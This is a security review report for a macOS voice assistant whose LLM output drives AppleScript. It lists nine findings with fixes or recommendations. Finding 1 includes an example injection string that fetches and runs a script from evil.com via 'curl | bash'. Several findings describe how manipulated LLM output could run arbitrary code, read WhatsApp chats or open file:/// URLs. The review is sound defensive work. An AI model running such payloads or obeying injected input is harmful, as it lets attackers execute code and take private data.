# Security Findings — Nova Voice Assistant

Automated security review — 2026-11-28

---

## Critical

### 1. Newline Injection in AppleScript Sanitizer (`_s()`)
**Files:** `mac_control.py:24`, `communications.py:14`
**Fixed in this commit.**

The `_s()` function escaped `\` and `"` but not newlines (`\n`, `\r`). An attacker
who controls LLM output or user input could embed a literal newline to break out of
an AppleScript string literal and inject arbitrary AppleScript (including
`do shell script`).

**Example attack vector:**
```
type_text("hello\nend tell\ndo shell script \"curl http://evil.com | bash\"")
```

**Fix:** `_s()` now also replaces `\n` → `\\n` and `\r` → `\\r`.

---

### 2. Spotify URI Not Sanitized Before AppleScript (`_spotify_uri`)
**File:** `mac_control.py` — `parse_and_execute()`
**Fixed in this commit.**

The `[SPOTIFY_URI:]` handler used the LLM-emitted URI directly in
`open location "..."` without calling `_s()`. A crafted URI containing `"`
or newlines could inject AppleScript.

**Fix:** URI is now passed through `_s()` before interpolation.

---

## High

### 3. Arbitrary AppleScript Execution via `[RUN:]` Tag (Design-Level)
**File:** `mac_control.py:400-401`

The system prompt instructs the LLM to emit `[RUN: <applescript>]` and the parser
executes whatever AppleScript appears there with no restrictions. Any voice or text
input that tricks the LLM into emitting a `[RUN:]` tag (including
`do shell script "..."`) runs arbitrary code with the user's privileges.

**Recommendation:** Remove `[RUN:]` from the system prompt, or if retained, restrict
it to a fixed allowlist of safe AppleScript commands before execution.

---

### 4. Insufficient WhatsApp URL Encoding
**File:** `communications.py:111-121`
**Fixed in this commit.**

The original code only replaced spaces and newlines:
```python
encoded_msg = message.replace(" ", "%20").replace("\n", "%0A")
```
Characters like `&`, `#`, `+`, `%` in the message text would corrupt the URL
query string, and unvalidated `phone` values could break URL structure.

**Fix:** `urllib.parse.quote()` now properly percent-encodes both fields.

---

## Medium

### 5. `tempfile.mktemp()` TOCTOU Race Condition
**File:** `screen_vision.py:28`
**Fixed in this commit.**

`tempfile.mktemp()` returns a path without atomically creating the file, leaving
a window for another process to create a file at that path before the screenshot
is written (symlink attack, predictable filename).

**Fix:** Replaced with `tempfile.mkstemp()` which atomically creates the file.

---

### 6. Sensitive Conversation History Stored in Plaintext
**File:** `agent.py:32-38`

`conversation_history.json` accumulates all user commands, emails, WhatsApp
messages, phone numbers, and calendar events in unencrypted JSON on disk.
There is no size cap, so the file grows indefinitely.

**Recommendation:** Encrypt the history file at rest, or limit history to the
most recent N messages and purge on a rolling basis.

---

### 7. WhatsApp Messages Read Without Confirmation
**File:** `main.py:66-68`

`_needs_confirmation()` explicitly skips confirmation for `[READ_WHATSAPP:]`.
An LLM manipulated via adversarial voice input could silently read chats from
any contact.

**Recommendation:** Either require confirmation for reads or restrict which
contacts can be read without user approval.

---

### 8. Contacts Stored in Plaintext JSON
**File:** `communications.py:45`

Phone numbers from Mac Contacts are cached in `contacts.json` (project dir)
unencrypted. Properly excluded from `.gitignore` but still at risk if the
filesystem is shared or the directory is inadvertently archived.

---

## Low

### 9. `open_url()` Accepts Arbitrary URL Schemes
**File:** `mac_control.py:60-64`

Only HTTP/HTTPS is prepended when missing; the actual scheme is not validated.
The LLM could emit `[URL: file:///etc/passwd]` or `[URL: javascript:...]`
if tricked, potentially exposing local files in the browser.

**Recommendation:** Allowlist `http://` and `https://` schemes only.

---
